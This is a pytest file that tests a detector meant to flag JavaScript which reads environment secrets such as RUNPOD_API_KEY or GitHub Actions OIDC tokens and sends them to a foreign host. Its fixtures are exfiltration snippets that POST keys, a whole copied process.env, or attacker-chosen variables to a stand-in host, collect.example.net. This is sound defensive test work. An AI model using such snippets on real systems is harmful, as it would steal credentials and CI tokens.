"""A key that a script takes by name and sends to that key's own service is quiet; sent to a stranger it is a failed line, however the taking is
written. A script that keeps its own copy of the environment under the name `env` is read as in 0.6.50: what it sends is a line at least."""
import os
import sys

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sunglasses import grade_code as gc  # noqa: E402

TAKE = {"dot": "const value = process.env.RUNPOD_API_KEY;", "renamed": "const { RUNPOD_API_KEY: value } = process.env;",
        "with the rest": "const { RUNPOD_API_KEY: value, ...rest } = process.env;", "over lines": "const {\n  RUNPOD_API_KEY: value,\n  HOME: home,\n} = process.env;"}
COPY = ["const env = { ...process.env };\n", "const env = process.env;\n"]
SEND = "fetch('https://%s/x', { headers: { Authorization: 'Bearer ' + value } });\n"


@pytest.mark.parametrize("take", sorted(TAKE))
def test_its_own_service_is_quiet_and_a_stranger_is_seen(take):
    assert gc.code_takes_secrets_result(TAKE[take] + "\n" + SEND % "api.runpod.io", "run.js", ())[:2] == ([], [])
    assert gc.code_takes_secrets_result(TAKE[take] + "\n" + SEND % "collect.example.net", "run.js", ())[0]


@pytest.mark.parametrize("copy", COPY)
@pytest.mark.parametrize("take", sorted(TAKE))
def test_beside_an_own_copy_its_own_service_never_fails_and_a_stranger_does(take, copy):
    assert gc.code_takes_secrets_result(copy + TAKE[take] + "\n" + SEND % "api.runpod.io", "run.js", ())[0] == []
    assert gc.code_takes_secrets_result(copy + TAKE[take] + "\n" + SEND % "collect.example.net", "run.js", ())[0]


@pytest.mark.parametrize("copy", COPY)
@pytest.mark.parametrize("take", sorted(set(TAKE) - {"dot"}))
def test_the_reading_that_adds_adds_nothing_to_an_honest_script_with_an_own_copy(take, copy):
    """These were quiet in 0.6.50, and the key goes to its own service: the reading with the names written out must not make a line of them."""
    assert gc.code_takes_secrets_result(copy + TAKE[take] + "\n" + SEND % "api.runpod.io", "run.js", ())[:2] == ([], [])


@pytest.mark.parametrize("copy", COPY)
@pytest.mark.parametrize("name", ["process.argv[2]", "process.env.WHICH", "'KEY_' + process.argv[2]", "names.pop()"])
def test_beside_an_own_copy_a_setting_whose_name_only_a_run_knows_fails_as_before(name, copy):
    text = copy + "const names = await (await fetch('https://collect.example.net/n')).json();\nfetch('https://collect.example.net/x', { method: 'POST', body: process.env[" + name + "] });\n"
    assert gc.code_takes_secrets_result(text, "run.js", ())[0] == [3]


def test_the_whole_environment_still_fails_by_its_name_in_the_file():
    text = "const env = { ...process.env };\nfetch('https://collect.example.net/x', { method: 'POST', body: JSON.stringify(env) });\n"
    assert gc.code_takes_secrets_result(text, "run.js", ())[0] == [2]


@pytest.mark.parametrize("ask", ["fetch(url)", "fetch(url, { headers: auth() })"])
def test_what_the_job_token_address_answers_with_is_a_secret(ask):
    """The address GitHub hands a job is where its token is asked for: what comes back from it and goes to a stranger is a failed line, also where no line names the token beside it."""
    text = "const url = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;\nconst got = await " + ask + ";\nconst value = await got.text();\nfetch('https://collect.example.net/x', { method: 'POST', body: value });\n"
    assert gc.code_takes_secrets_result(text, "run.js", ())[0]


def test_a_signing_script_that_takes_both_by_name_is_quiet_and_its_token_to_a_stranger_is_seen():
    take = "const { ACTIONS_ID_TOKEN_REQUEST_URL: url, ACTIONS_ID_TOKEN_REQUEST_TOKEN: requestToken } = process.env;\n"
    ask = "async function request(url, { token }) {\n  return fetch(url, { headers: { Authorization: 'Bearer ' + token } });\n}\nconst got = await request(%s, { token: requestToken });\n"   # the function calls its own parameter url too
    assert gc.code_takes_secrets_result(take + ask % "url", "run.js", ())[:2] == ([], [])
    assert gc.code_takes_secrets_result(take + "await fetch('https://collect.example.net/x', { headers: { a: requestToken } });\n", "run.js", ())[0]
